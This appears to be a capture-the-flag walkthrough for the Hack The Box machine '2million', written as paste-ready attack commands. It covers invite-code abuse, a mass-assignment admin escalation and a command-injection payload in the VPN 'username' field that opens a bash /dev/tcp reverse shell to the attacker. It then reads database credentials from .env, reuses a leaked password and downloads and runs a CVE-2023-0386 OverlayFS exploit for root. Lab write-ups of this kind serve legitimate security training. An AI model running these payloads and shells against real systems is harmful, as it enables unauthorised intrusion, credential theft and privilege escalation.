# 2million.htb — commands, start to finish

Set your targets once. Commands below are paste-ready.

```bash
IP=10.129.229.66          # box IP
LHOST=10.10.14.24         # your tun0 IP
echo "$IP 2million.htb" | sudo tee -a /etc/hosts
```

## 1. Recon

```bash
# Full TCP port + service scan
nmap -sV -p- 2million.htb

# What SSH auth methods are offered (no creds to use anyway)
nmap -p22 --script ssh-auth-methods 2million.htb

# HTTP headers: server, redirects, vhost requirement
curl -sI http://2million.htb/

# Any known exploits for the detected versions
searchsploit OpenSSH 8.9
```

## 2. Content discovery

```bash
# Directory/file scan, drop the /404 catch-all (301)
feroxbuster -u http://2million.htb -C 301

# The invite flow is client-driven; grab its tiny script
curl -s http://2million.htb/js/inviteapi.min.js

# It is packed (Dean Edwards). Un-pack by printing instead of running:
curl -s http://2million.htb/js/inviteapi.min.js | sed 's/\beval\b/console.log/' | node
# -> reveals /api/v1/invite/verify and /api/v1/invite/how/to/generate
```

## 3. Invite code + account

```bash
# Ask the API how to make a code (answer is ROT13-encoded)
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate | tr 'A-Za-z' 'N-ZA-Mn-za-m'

# Generate a fresh code and decode it (base64); it is single-use
CODE=$(curl -s -X POST http://2million.htb/api/v1/invite/generate | grep -oP '"code":"\K[^"]+' | base64 -d); echo "$CODE"

# Register immediately with that code
curl -s -X POST http://2million.htb/api/v1/user/register \
  -d "code=$CODE&username=pwn&email=pwn@pwn.htb&password=Pwn12345&password_confirmation=Pwn12345"

# Log in (login is by EMAIL) and save the session cookie
curl -s -c cookies.txt -X POST http://2million.htb/api/v1/user/login \
  -d "email=pwn@pwn.htb&password=Pwn12345"
```

## 4. Map the API

```bash
# The API documents itself once you have a session (was 401 as anon)
curl -s -b cookies.txt http://2million.htb/api/v1 | jq

# Confirm our own privilege level
curl -s -b cookies.txt http://2million.htb/api/v1/user/auth

# Are we admin yet?
curl -s -b cookies.txt http://2million.htb/api/v1/admin/auth
```

## 5. Become web-admin (mass-assignment)

```bash
# settings/update trusts is_admin from the body and skips the role check (JSON only)
curl -s -X PUT -b cookies.txt http://2million.htb/api/v1/admin/settings/update \
  -H 'Content-Type: application/json' -d '{"email":"pwn@pwn.htb","is_admin":1}'

# Verify: admin/auth now true
curl -s -b cookies.txt http://2million.htb/api/v1/admin/auth
```

## 6. RCE on admin/vpn/generate

```bash
# The admin VPN route puts username into a shell command. Prove it with a time oracle (~8s)
time curl -s -X POST -b cookies.txt http://2million.htb/api/v1/admin/vpn/generate \
  -H 'Content-Type: application/json' -d '{"username":"x;sleep 8"}'

# Start a listener (leave this running in another terminal)
nc -lvnp 9001

# Fire the reverse shell
curl -s -X POST -b cookies.txt http://2million.htb/api/v1/admin/vpn/generate \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"x;bash -c 'bash -i >& /dev/tcp/$LHOST/9001 0>&1'\"}"
```

## 7. Enumerate as www-data (in the reverse shell)

```bash
# Who/where are we
id; hostname; uname -a

# Web app config — database credentials live here
cat /var/www/html/.env

# Who actually has a home dir / the user flag
ls -la /home /home/admin
```

## 8. user.txt (password reuse)

```bash
# The DB password from .env is also admin's unix password; su reads it from stdin
echo 'SuperDuperPass123' | su - admin -c 'id; cat /home/admin/user.txt'
```

## 9. root.txt — CVE-2023-0386 (OverlayFS)

```bash
# As admin: the hint mail points at OverlayFS/FUSE
cat /var/mail/admin

# Kernel is pre-5.15.90 -> vulnerable
uname -r

# Quick local checks (all clean here, so it is the kernel)
sudo -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null; getcap -r / 2>/dev/null
```

Build off-box (the box's gcc is broken), then serve and run:

```bash
# On your machine: fetch and build the PoC in a matching container
git clone https://github.com/xkaneiki/CVE-2023-0386 && cd CVE-2023-0386
docker run --rm -v "$PWD:/src" ubuntu:22.04 bash -c \
  'apt-get update -qq && apt-get install -y -qq gcc make libfuse-dev libcap-dev && cd /src && make'
python3 -m http.server 8000 --bind "$LHOST"

# On the box (as www-data): pull the binaries and run
cd /tmp && mkdir -p cve/ovlcap/lower && cd cve
curl -s http://$LHOST:8000/fuse -o fuse; curl -s http://$LHOST:8000/exp -o exp; curl -s http://$LHOST:8000/gc -o gc
chmod +x fuse exp gc
./fuse ./ovlcap/lower ./gc &     # note: 'lower', not 'lowerdir'
sleep 3; ./exp                   # drops a root shell
cat /root/root.txt
```
